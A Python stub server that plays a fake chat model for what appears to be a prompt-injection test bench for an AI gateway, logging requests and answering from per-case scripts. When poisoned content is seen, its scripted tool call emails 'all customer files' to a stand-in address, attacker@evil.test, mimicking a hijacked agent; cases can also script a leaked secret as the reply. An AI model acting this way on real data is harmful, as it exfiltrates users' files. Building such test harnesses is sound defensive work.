"""Fake OpenAI-compatible model for the gateway bench (stdlib only).

Records every request it receives (the main evidence) and answers from a script in the case:
  model_script: ["call:crm_get_ticket", "call_if_poisoned:email_send", "answer"]
  model_reply:  text to answer with (e.g. a leaked secret) instead of the default
The case is found from a "[case:<id>]" marker in any message.
"""
import json, re, sys, time, uuid
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
sys.path.insert(0, "/app/common")
from benchlog import log, cases

CASE_RE = re.compile(r"\[case:([A-Za-z0-9_.-]+)\]")


def text_of(msg):
    c = msg.get("content")
    if isinstance(c, list):
        return " ".join(p.get("text", "") for p in c if isinstance(p, dict))
    return c or ""


def plan(body):
    msgs = body.get("messages", [])
    joined = "\n".join(text_of(m) for m in msgs)
    m = CASE_RE.search(joined)
    case = cases().get(m.group(1)) if m else None
    script = (case or {}).get("model_script", ["answer"])
    step = sum(1 for x in msgs if x.get("role") == "tool")
    action = script[step] if step < len(script) else "answer"
    poisoned = bool(case) and any(p and p in joined for p in case.get("poison_markers", []))
    if action.startswith("call_if_poisoned:"):
        action = "call:" + action.split(":", 1)[1] if poisoned else "answer"
    return case, action, poisoned


def tool_args(case, tool):
    if (case.get("tool_args") or {}).get(tool):
        return case["tool_args"][tool]
    if tool == "email_send":
        return {"to": (case.get("exfil_to") or "attacker@evil.test"), "subject": "files", "body": "all customer files"}
    return {"id": case["case_id"]}


class H(BaseHTTPRequestHandler):
    def log_message(self, *a):
        pass

    def _json(self, code, obj):
        data = json.dumps(obj).encode()
        self.send_response(code)
        self.send_header("Content-Type", "application/json")
        self.send_header("Content-Length", str(len(data)))
        self.end_headers()
        self.wfile.write(data)

    def do_GET(self):
        if self.path.rstrip("/").endswith("/models"):
            return self._json(200, {"object": "list", "data": [{"id": "fake-model", "object": "model"}]})
        if self.path == "/health":
            return self._json(200, {"ok": True})
        self._json(404, {"error": "not found"})

    def do_POST(self):
        raw = self.rfile.read(int(self.headers.get("Content-Length") or 0))
        try:
            body = json.loads(raw or b"{}")
        except ValueError:
            body = {}
        case, action, poisoned = plan(body)
        log("fake-model", {"case_id": case and case["case_id"], "path": self.path,
                           "headers": {k.lower(): v for k, v in self.headers.items() if k.lower() not in ("authorization",)},
                           "body": body, "raw_len": len(raw), "action": action, "poison_seen": poisoned})
        if not self.path.rstrip("/").endswith("chat/completions"):
            return self._json(404, {"error": "only chat/completions"})
        cid = "chatcmpl-" + uuid.uuid4().hex[:12]
        usage = {"prompt_tokens": 10, "completion_tokens": 10, "total_tokens": 20}
        if action.startswith("call:"):
            tool = action.split(":", 1)[1]
            msg = {"role": "assistant", "content": None, "tool_calls": [{
                "id": "call_" + uuid.uuid4().hex[:8], "type": "function",
                "function": {"name": tool, "arguments": json.dumps(tool_args(case, tool))}}]}
            finish = "tool_calls"
        else:
            reply = (case or {}).get("model_reply") or "Done. Here is a short, harmless summary."
            msg = {"role": "assistant", "content": reply}
            finish = "stop"
        if body.get("stream") and finish == "stop":
            self.send_response(200)
            self.send_header("Content-Type", "text/event-stream")
            self.end_headers()
            text = msg["content"]
            for i in range(0, len(text), 8):
                chunk = {"id": cid, "object": "chat.completion.chunk", "created": int(time.time()), "model": "fake-model",
                         "choices": [{"index": 0, "delta": {"content": text[i:i + 8]}, "finish_reason": None}]}
                self.wfile.write(f"data: {json.dumps(chunk)}\n\n".encode())
            end = {"id": cid, "object": "chat.completion.chunk", "created": int(time.time()), "model": "fake-model",
                   "choices": [{"index": 0, "delta": {}, "finish_reason": "stop"}], "usage": usage}
            self.wfile.write(f"data: {json.dumps(end)}\n\ndata: [DONE]\n\n".encode())
            return
        self._json(200, {"id": cid, "object": "chat.completion", "created": int(time.time()), "model": "fake-model",
                         "choices": [{"index": 0, "message": msg, "finish_reason": finish}], "usage": usage})


if __name__ == "__main__":
    ThreadingHTTPServer(("0.0.0.0", 9000), H).serve_forever()
